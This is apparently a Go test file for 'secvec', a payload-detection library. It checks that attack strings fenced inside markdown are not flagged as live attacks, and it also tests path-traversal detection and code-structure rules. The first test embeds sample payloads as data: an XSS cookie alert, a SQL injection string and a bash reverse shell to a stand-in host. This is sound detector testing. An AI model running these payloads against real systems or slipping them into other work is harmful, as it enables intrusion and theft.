package secvec_tests

import (
	"go/ast"
	"go/parser"
	"go/token"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"github.com/yaklang/minirehs/ragel"
	"github.com/yaklang/secvec"
)

func TestFourteenBacktickMarkdownFenceSingleToggle(t *testing.T) {

	fence14 := strings.Repeat("`", 14)

	doc := "# Security Testing Examples\n\n" +
		"Below are common reference payloads used in the security assessment guide for the staging environment.\n" +
		"Always execute the checks strictly in the isolated lab with proper authorization.\n\n" +
		fence14 + "markdown\n" +
		"<script>alert(document.cookie)</script>\n" +
		"1' OR '1'='1\n" +
		"bash -i >& /dev/tcp/192.0.2.10/4444 0>&1\n" +
		fence14 + "\n\n" +
		"Please ensure that all input validation controls in the gateway block the examples above with zero bypasses before shipping.\n"

	for _, reader := range actionProfiles(t, secvec.PayloadActionOptions{}) {
		var xss, shell ragel.ChainProgress
		var called bool
		endCtx, err := reader.ScanFrom([]byte(doc), 0, func(a ragel.FlowActions) {
			called = true
			var ok bool
			xss, ok = a.Chain(ragel.TrackRaw, "xss_script_open")
			if !ok {
				t.Fatal("missing xss_script_open")
			}
			shell, ok = a.Chain(ragel.TrackRaw, "cmd_shell_exec")
			if !ok {
				t.Fatal("missing cmd_shell_exec")
			}
		})
		if err != nil || !called {
			t.Fatalf("action delivery failed: %v", err)
		}
		if (endCtx & ragel.CtxMarkdownFence) != 0 {
			t.Fatalf("expected CtxMarkdownFence closed after balanced 14-backtick fences, endCtx=%#x", endCtx)
		}
		if unf := xss.Unfenced; unf != 0 {
			t.Fatalf("expected 0 unfenced xssScriptOpen hits inside 14-backtick fence, got %d", unf)
		}
		if unf := shell.Unfenced; unf != 0 {
			t.Fatalf("expected 0 unfenced cmdShellExec hits inside 14-backtick fence, got %d", unf)
		}

	}
	rep := secvec.AnalyzeDocument([]byte(doc), secvec.SensitivityBalanced)
	if rep.DominantGenre == "attack" {
		t.Fatalf("expected 14-backtick fenced doc not to classify as DominantGenre=attack; report=%+v", rep)
	}
}

// Once a relative reference is invalid, later matches still belong to
// their own fence and track. Only additional reference windows are inert.
func TestRelativeReferenceGuard(t *testing.T) {
	for _, reader := range actionProfiles(t, secvec.PayloadActionOptions{InlineDecode: true}) {
		for _, tc := range []struct {
			raw               string
			start             ragel.ContextFlag
			track             ragel.TrackKind
			unfenced, invalid bool
		}{
			{"(../../images/banner.png)", 0, ragel.TrackRaw, true, false},
			{"../guide.md", 0, ragel.TrackRaw, true, true},
			{"../guide.md", ragel.CtxMarkdownFence, ragel.TrackRaw, false, true},
			{"../guide.md\n" + strings.Repeat("`", 3) + "\n../index.md", ragel.CtxMarkdownFence, ragel.TrackRaw, true, true},
			{"%2E%2E%2Fdocs%2Fguide.md", 0, ragel.TrackDecoded, true, true},
			{"%28..%2F..%2Fimages%2Fbanner.png%29", 0, ragel.TrackDecoded, true, false},
			{strings.Repeat("../", 64) + "path", 0, ragel.TrackRaw, true, true},
			{"(../docs/readme)", 0, ragel.TrackRaw, true, false},
		} {
			b := []byte(tc.raw)
			n := 0
			err := reader.ScanBatch([][]byte{b}, tc.start, func(i int, a ragel.FlowActions) {
				n++
				if i != 0 {
					t.Fatalf("unexpected index %d", i)
				}
				seen := namedFlag(t, a, tc.track, "has_dot_dot_slash")
				invalid := namedFlag(t, a, tc.track, "rel_path_invalid")
				unfenced := namedUnfenced(t, a, tc.track, "has_dot_dot_slash")
				if !seen || invalid != tc.invalid || unfenced != tc.unfenced {
					t.Fatalf("reference %q track %d start %d observed=%v invalid=%v unfenced=%v", tc.raw, tc.track, tc.start, seen, invalid, unfenced)
				}
			})
			if err != nil || n != 1 {
				t.Fatalf("batch delivery count %d: %v", n, err)
			}
		}
	}
}

// A prefilter may certify a field or enqueue it unchanged. Incomplete
// speculative lanes would need a second execution on the same input.
func TestHTTPUnresolvedFieldsHaveOneExecution(t *testing.T) {
	files := token.NewFileSet()
	for _, path := range []string{"http_regions.go", "sparse_active_v042.go"} {
		f, err := parser.ParseFile(files, filepath.Join("..", path), nil, 0)
		if err != nil {
			t.Fatal(err)
		}
		ast.Inspect(f, func(n ast.Node) bool {
			if s, ok := n.(*ast.SelectorExpr); ok {
				method := s.Sel.Name
				if method == "RegionScope" || method == "MaterializeCurrent" || strings.HasPrefix(method, "Push") && strings.HasSuffix(method, "ZeroSignal") {
					t.Errorf("%s must use one complete region execution, found %s", files.Position(s.Pos()), method)
				}
			}
			return true
		})
	}
}

// Activation in SecVec may declare the automaton or format its event
// list. The field bytes are traversed only by the Minirehs plan.
func TestIslandActivationUsesCompiledPlan(t *testing.T) {
	files := token.NewFileSet()
	f, err := parser.ParseFile(files, filepath.Join("..", "island_lamps_v042.go"), nil, 0)
	if err != nil {
		t.Fatal(err)
	}
	targets := map[string]string{"igniteL1ASCII": "buf", "igniteL1Symbols": "raw"}
	for _, decl := range f.Decls {
		fn, ok := decl.(*ast.FuncDecl)
		if !ok {
			continue
		}
		name := fn.Name.Name
		raw, ok := targets[name]
		if !ok {
			continue
		}
		delete(targets, name)
		count := 0
		ast.Inspect(fn.Body, func(n ast.Node) bool {
			switch v := n.(type) {
			case *ast.IndexExpr:
				if x, ok := v.X.(*ast.Ident); ok && x.Name == raw {
					t.Errorf("%s: activation re-reads field bytes", files.Position(n.Pos()))
				}
			case *ast.RangeStmt:
				if x, ok := v.X.(*ast.Ident); ok && x.Name == raw {
					t.Errorf("%s: activation ranges over the field", files.Position(n.Pos()))
				}
			case *ast.SelectorExpr:
				switch v.Sel.Name {
				case "Activate":
					count++
				case "Next", "Peek", "Word", "Decimal", "Horizontal", "Step", "Prefix", "Classify", "Decode", "FeedChunk", "StartSymbolWord":
					t.Errorf("%s: activation consumes tokens outside the compiled plan", files.Position(n.Pos()))
				}
			}
			return true
		})
		if count != 1 {
			t.Errorf("%s: expected one activation plan, got %d", name, count)
		}
	}
	if len(targets) > 0 {
		t.Errorf("unchecked activation entries %v", targets)
	}
}

// TestZeroImperativeStringRescans enforces at AST level that the hot payload/document
// embedding pipeline uses one merged declarative Ragel ScanStream walk with zero
// "bytes" imports, zero imperative strings rescan calls, and zero secondary ScanStream helpers.
func TestZeroImperativeStringRescans(t *testing.T) {
	// These files have no production consumers. A reintroduction must
	// fail the gate even when it avoids the old helper names.
	requireRetired(t, "http_admission.go", "http_arena_dispatch.go", "fact_fastscreen.go")
	files := []string{
		"payload_embed.go",
		"payload_field_decode.go",
		"field_projections.go", "destination_plan.go",
		"field_literals.go", "field_binding.go",
		"http_field_plan.go", "http_admission_text.go", "http_cookie_apply.go", "http_form_plan.go",
		"island_words.go",
		"island_symbols.go",
		"payload_primitives.go",
		"payload_scalar_proof.go",
		"payload_scalar_literals.go",
		"http_behavior.go",
		"http_regions.go", "field_session.go", "fact_fold.go", "fact_http_protocol.go", "fact_argument.go",
		"morpheme_field.go",
		"morpheme_detection.go",
		"document.go",
		"segmenter.go",
		"canonical.go",
		"compiled_rules.go", "http_reference_column.go", "plans/accept.go",
		"fact_actions.go", "fact_sections.go", "projection_demands.go",
		"vector_math.go", "fact_plan.go", "fact_input.go", "fact_terminal.go", "fact_project.go", "fact_cookie.go", "fact_session.go", "fact_prediction.go", "fact_scalar.go", "fact_column.go", "scalar_retention.go",
	}
	for i, name := range files {
		files[i] = filepath.Join("..", name)
	}
	files = append(files, declarationSources(t)...)
	for _, pat := range []string{"../rules_*.go", "../fact_*.go", "../projector/*.go"} {
		matches, err := filepath.Glob(pat)
		if err != nil {
			t.Fatal(err)
		}
		for _, f := range matches {
			if !strings.HasSuffix(f, "_test.go") {
				files = append(files, f)
			}
		}
	}

	bannedStringsFuncs := map[string]bool{
		"Contains":      true,
		"ContainsAny":   true,
		"ContainsRune":  true,
		"HasPrefix":     true,
		"HasSuffix":     true,
		"Index":         true,
		"IndexAny":      true,
		"IndexByte":     true,
		"IndexFunc":     true,
		"LastIndex":     true,
		"LastIndexAny":  true,
		"LastIndexByte": true,
		"LastIndexFunc": true,
		"Count":         true,
		"Trim":          true,
		"TrimLeft":      true,
		"TrimRight":     true,
		"TrimSpace":     true,
		"TrimPrefix":    true,
		"TrimSuffix":    true,
	}
	bannedHelpers := map[string]bool{
		"hasPrefixFold":                 true,
		"hasSuffixFold":                 true,
		"indexFoldASCII":                true,
		"hasFoldLiteral":                true,
		"lowerView":                     true,
		"scanTextRuleFlags":             true,
		"scanHTTPWireFlags":             true,
		"interiorTLDConfusion":          true,
		"navigationHostView":            true,
		"remoteFileInclusionProofClean": true,
		"decodePunycodeLabel":           true,
	}

	fset := token.NewFileSet()
	seen := make(map[string]bool)
	for _, fname := range files {
		if seen[fname] {
			continue
		}
		seen[fname] = true
		f, err := parser.ParseFile(fset, fname, nil, 0)
		if err != nil {
			t.Fatalf("parse %s: %v", fname, err)
		}
		for _, imp := range f.Imports {
			if strings.Trim(imp.Path.Value, `"`) == "bytes" {
				t.Errorf("%s: forbidden import \"bytes\" in single-walk pipeline", fname)
			}
		}
		ast.Inspect(f, func(n ast.Node) bool {
			if ident, ok := n.(*ast.Ident); ok {
				switch ident.Name {
				case "RegionScope", "readView", "readField", "ActionBuffer", "MarkCleanComplete", "fieldVecCache":
					t.Errorf("%s: retired field access %s", fset.Position(ident.Pos()), ident.Name)
				}
			}
			call, ok := n.(*ast.CallExpr)
			if !ok {
				return true
			}
			pos := fset.Position(call.Pos())
			switch fn := call.Fun.(type) {
			case *ast.Ident:
				if bannedHelpers[fn.Name] {
					t.Errorf("%s:%d: forbidden imperative helper call %s()", fname, pos.Line, fn.Name)
				}
			case *ast.SelectorExpr:
				if bannedHelpers[fn.Sel.Name] {
					t.Errorf("%s:%d: forbidden imperative helper call %s()", fname, pos.Line, fn.Sel.Name)
				}
				if pkg, ok := fn.X.(*ast.Ident); ok && pkg.Name == "strings" && bannedStringsFuncs[fn.Sel.Name] {
					t.Errorf("%s:%d: forbidden rescan call strings.%s()", fname, pos.Line, fn.Sel.Name)
				}
			}
			return true
		})
	}

	plan := secvec.InspectPayloadCompilation()
	if mods := plan.Modules; len(mods) != 6 {
		t.Fatalf("expected 6 merged Ragel modules, got %d (%v)", len(mods), mods)
	}
	if nProd := plan.ProductDFAs; nProd < 1 {
		t.Fatalf("expected >= 1 compiled ProductDFA, got %d", nProd)
	}
	if plan.AlwaysOn != 0 {
		t.Fatalf("expected 0 always-on Teddy patterns, got %d", plan.AlwaysOn)
	}
}

// Field-side rules receive facts. Reintroducing a local scan or fallback
// substring matcher here would undo the work sharing between consumers.
func TestCompiledFieldPlansDoNotRescan(t *testing.T) {
	requireRetired(t, "http_scalar_plan.go", "http_scalar_flow.go", "http_scalar_observer.go", "http_admission.go")
	fset := token.NewFileSet()
	for _, name := range []string{"field_literals.go", "scalar_record_plan.go", "fact_project.go", "fact_terminal.go", "fact_argument.go", "http_field_plan.go", "http_admission_text.go", "plans/cookie/plan.go", "http_cookie_apply.go", "internal/fieldplan/field_schema.go", "internal/fieldplan/http_parameter_schema.go", "http_form_plan.go", "field_projections.go", "field_binding.go", "field_name_plan.go", "http_fast_ascii.go", "destination_plan.go", "island_words.go"} {
		f, err := parser.ParseFile(fset, filepath.Join("..", name), nil, 0)
		if err != nil {
			t.Fatal(err)
		}
		for _, node := range f.Decls {
			fn, ok := node.(*ast.FuncDecl)
			if !ok || fn.Body == nil {
				continue
			}
			ast.Inspect(fn.Body, func(n ast.Node) bool {
				switch v := n.(type) {
				case *ast.ForStmt, *ast.RangeStmt:
					if rng, ok := v.(*ast.RangeStmt); ok && name == "http_admission_text.go" && fn.Name.Name == "compileAdmissionText" {
						if call, ok := rng.X.(*ast.CallExpr); ok && len(call.Args) == 0 {
							if ref, ok := call.Fun.(*ast.SelectorExpr); ok && ref.Sel.Name == "PrototypeLiterals" {
								if pkg, ok := ref.X.(*ast.Ident); ok && pkg.Name == "fieldplan" {
									break
								}
							}
						}
						if table, ok := rng.X.(*ast.Ident); ok && table.Name == "values" {
							break
						}
					}
					if rng, ok := v.(*ast.RangeStmt); ok && name == "http_form_plan.go" && fn.Name.Name == "compileFormFields" {
						if table, ok := rng.X.(*ast.Ident); ok && table.Name == "segmentByte" {
							break
						} // compile-time byte classes
					}
					pairCursor := name == "http_cookie_apply.go" && fn.Name.Name == "consumeCookiePairs" || name == "http_form_plan.go" && fn.Name.Name == "extractPairs"
					if loop, ok := v.(*ast.ForStmt); ok && pairCursor {
						if call, ok := loop.Cond.(*ast.CallExpr); ok {
							if sel, ok := call.Fun.(*ast.SelectorExpr); ok && sel.Sel.Name == "Next" {
								break // typed pair cursor, not a loop over input bytes
							}
						}
					}
					if name != "field_projections.go" || fn.Name.Name != "release" {
						t.Errorf("%s: put byte parsing in the compiled field plan", fset.Position(n.Pos()))
					}
				case *ast.CallExpr:
					var callee string
					switch c := v.Fun.(type) {
					case *ast.Ident:
						callee = c.Name
					case *ast.SelectorExpr:
						callee = c.Sel.Name
					}
					switch callee {
					case "hasToken", "otHas", "otIndexAt", "seekToken", "fastSeekFoldedVerified", "fastSeekLowerNeedle", "fastSeekTokenAnyFold", "ScanStream", "ScanRegion":
						t.Errorf("%s: %s cannot rescan a projected field", fset.Position(n.Pos()), callee)
					}
				}
				return true
			})
		}
	}
}

// Position queries on subspans must not grow local byte walkers again.
func TestLiteralQueryOwnership(t *testing.T) {
	requireRetired(t, "http_orm_sql_verify.go")
	fset := token.NewFileSet()
	for _, path := range []string{"byte_spans.go", "http_deobfuscate.go", "http_screen.go", "fact_http_protocol.go", "deser_classical.go", "http_cookie_assignment.go", "http_protocols.go", "field_binding.go", "sparse_active_v042.go", "http_behavior.go"} {
		f, err := parser.ParseFile(fset, filepath.Join("..", path), nil, 0)
		if err != nil {
			t.Fatal(err)
		}
		for _, decl := range f.Decls {
			fn, ok := decl.(*ast.FuncDecl)
			if !ok {
				continue
			}
			switch fn.Name.Name {
			case "classicalKeyMayChangeView", "fastClassicalKeyMayChangeView", "hasBeanOrBracketPrototypePath", "hasPrototypePollutionPath", "isPolymorphicTypeKeyName", "containsAnyFold", "indexFoldASCII", "indexFoldBytes", "firstByteSpan", "foldedPairStart", "fastSeekFoldedVerified", "containsScalarFold":
				t.Errorf("%s: retired literal walker %s", fset.Position(fn.Pos()), fn.Name.Name)
			case "fastSeekLowerNeedle", "fastSeekTokenAnyFold", "containsMIMEFoldASCII", "bindingOf", "binding", "hasNameToken":
				ast.Inspect(fn.Body, func(n ast.Node) bool {
					switch n.(type) {
					case *ast.ForStmt, *ast.RangeStmt:
						t.Errorf("%s: use the declared literal plan", fset.Position(n.Pos()))
					}
					return true
				})
			}
		}
	}
}

func requireRetired(t *testing.T, paths ...string) {
	t.Helper()
	for _, file := range paths {
		if _, err := os.Lstat(filepath.Join("..", file)); !os.IsNotExist(err) {
			t.Errorf("retired parser must stay out of the build: %s (stat=%v)", file, err)
		}
	}
}
